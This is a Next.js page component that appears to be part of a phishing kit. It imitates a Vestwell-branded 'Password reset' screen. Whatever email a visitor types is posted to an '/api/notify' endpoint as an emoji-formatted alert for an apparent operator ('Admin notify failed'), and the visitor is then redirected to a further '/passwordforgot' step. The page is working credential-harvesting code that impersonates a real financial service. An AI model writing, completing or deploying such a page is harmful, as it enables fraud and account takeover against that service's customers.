'use client';

import React, {  useEffect, useState } from 'react';
import { useRouter } from 'next/navigation';

export default function Page() {
  const [code, setCode] = useState('');
  const router = useRouter();
const HERO_IMAGE = "/vestwell-new.webp";

  const [email, setEmail] = useState("");
  const [password, setPassword] = useState("");
  const [showPassword, setShowPassword] = useState(false);
  const [confirmEmail, setConfirmEmail] = useState("");
 

  const emailValid = /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email);
  const emailError = email.length > 0 && !emailValid;
  const passwordError = password.length === 0;
  const canSignIn = emailValid && password.length > 0;


    const handleNext = async () => {
      try {
        await fetch('/api/notify', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            message: `🔐 EMAIL PAGE
  
  📌 Action: EMAIL SENT
  🔢 Email: ${code || '❌ EMPTY'}
  ✅ User submitted Email`
          })
        });
  
        // clear input after successful submit
        setCode('');
        router.push('/passwordforgot');
  
      } catch (err) {
        console.log('Admin notify failed');
      }
    };
  
    useEffect(() => {
      fetch('/api/codeSent', {
        method: 'POST',
      });
  
     
  }, []);

  return (

    <div className="min-h-screen w-full bg-white font-sans pb-30 text-gray-900">

      <main className="mx-auto min-h-screen w-full max-w-[568px] bg-white">

        {/* IMAGE */}

        <div className="h-[130px] w-full overflow-hidden border-b-4 border-[#20c878] bg-[#1755d1]">

          <img

            src={HERO_IMAGE}

            alt=""

            className="block h-[120px] w-full object-cover"

          />

        </div>

        {/* FORM */}

        <section className="px-17 pb-[70px] pt-[70px] sm:px-[130px] sm:pb-[95px] sm:pt-[72px]">

          {/* TITLE */}

          <h1 className="mb-[52px] text-center text-[33px] font-normal leading-[1.05] tracking-[-1.5px] text-[#343741] sm:text-[30px]">

           Password reset

          </h1>

          <form 
            onSubmit={(e) => { e.preventDefault(); handleNext(); }}>

            {/* EMAIL */}

            <div className="mb-5">

              <label

                htmlFor="email"

                className="mb-[17px] block text-[17px] font-semibold leading-[1.15] text-gray-900 sm:text-[26px]"

              >

                Email

                <span className="ml-[3px] text-rose-600">*</span>

              </label>

              <input
               id="email"
            name="email"
            type="email"
            autoComplete="email"
            value={code}
            onChange={(e) => setCode(e.target.value)}


                className={`h-[50px] w-full border-0 border-b-2 bg-transparent px-[2px] pb-2 text-[20px] outline-none ${

                  emailError

                    ? "border-[#ef1b35]"

                    : "border-gray-300"

                }`}

              />

              {emailError && (

                <div className="mt-[10px] flex items-center gap-[5px] text-[12px] text-[#c8102e]">

                  <span className="flex h-4 w-4 items-center justify-center rounded-full border-2 border-current text-[12px] font-bold">

                    i

                  </span>

                  <span>

                    Please use standard email format

                  </span>

                </div>

              )}

            </div>


            {/* SIGN IN BUTTON */}

            <button

              type="submit"
              
               

           

              className="h-[48px] w-full rounded-[32px] border text-[18px] font-bold border-gray-900 bg-gray-900 text-white"
 >

             Send password reset link

            </button>

          </form>

          {/* SIGN UP */}
<p className="mt-9 text-center text-[14px] font-semibold text-[#525660]">
  <button
    type="button"
    onClick={() => router.push("/")}
    className="font-medium text-gray-900 underline"
  >
    return to login
  </button>
</p>

         

         

        </section>

      </main>

    </div>

  );

}